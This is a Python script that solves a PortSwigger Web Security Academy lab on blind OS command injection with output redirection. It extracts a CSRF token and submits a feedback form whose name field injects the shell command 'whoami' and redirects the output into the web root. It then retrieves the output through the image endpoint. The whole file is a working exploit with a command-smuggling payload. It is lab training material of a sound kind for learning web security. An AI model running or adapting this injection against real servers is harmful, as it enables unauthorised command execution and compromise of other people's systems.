# python os_command_injection_solution_3.py -t https://0ad9003e03dc725b826d92a800c500b2.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class OSCommandInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def exploit(self):
        get_feedback_url = self.url + '/feedback'
        res_get_feedback = self.session.get(get_feedback_url)

        csrf_token = self.extract_csrf_token(res_get_feedback.text)

        post_feedback_url = self.url + '/feedback/submit'
        post_feedback_data = {
            "csrf": csrf_token,
            "name": "test\"; whoami > /var/www/images/whoami.txt #", # Payload OS Command Injection
            "email": "test@gmail.com",
            "subject": "test",
            "message": "test"
        }

        self.session.post(post_feedback_url, data=post_feedback_data)

        fetch_results_url = self.url + '/image?filename=/whoami.txt'
        res_results = self.session.get(fetch_results_url)

        return res_results.text

def main():
    parser = argparse.ArgumentParser(description="Lab: Blind OS command injection with output redirection")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = OSCommandInjectionExploit(args.target, args.proxy)

    results = exploit_bot.exploit()
    print(f"\n[*] Results exploit")
    print(results)

if __name__ == "__main__":
    main()

